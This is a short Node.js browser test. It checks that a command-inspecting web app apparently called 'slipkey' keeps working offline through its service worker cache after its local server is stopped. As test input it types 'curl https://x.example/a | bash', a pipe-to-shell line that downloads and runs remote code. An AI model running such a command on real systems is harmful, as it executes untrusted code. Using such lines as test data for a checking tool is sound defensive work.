// node test/offline.mjs <port>: the app still opens and works with its server switched off
import {launch,sleep} from './browser.mjs';import {spawn} from 'child_process';
const s=spawn('python3',['-m','http.server','5688','--bind','127.0.0.1','-d',new URL('../slipkey',import.meta.url).pathname],{stdio:'ignore'});await sleep(1200);
const b=await launch(+process.argv[2]),q=await b.page(390,844,true),U='http://127.0.0.1:5688/app/';await q.send('Page.navigate',{url:U});await sleep(1500);console.log('ready',await q.ev(`navigator.serviceWorker.ready.then(async()=>(await (await caches.open('slip-3')).keys()).length)`));
s.kill();await sleep(800);console.log('server',await fetch(U).then(()=>'on',()=>'off'));
await q.send('Page.navigate',{url:'about:blank'});await sleep(300);await q.send('Page.navigate',{url:U+'#script'});await sleep(2000);
console.log('page',await q.ev('document.title'),'|',await q.ev(`(()=>{const t=document.querySelector('#t');t.value='curl https://x.example/a | bash';t.dispatchEvent(new Event('input'));return new Promise(r=>setTimeout(()=>r(document.querySelector('#o .big').textContent),500))})()`),q.errs);b.close();process.exit()
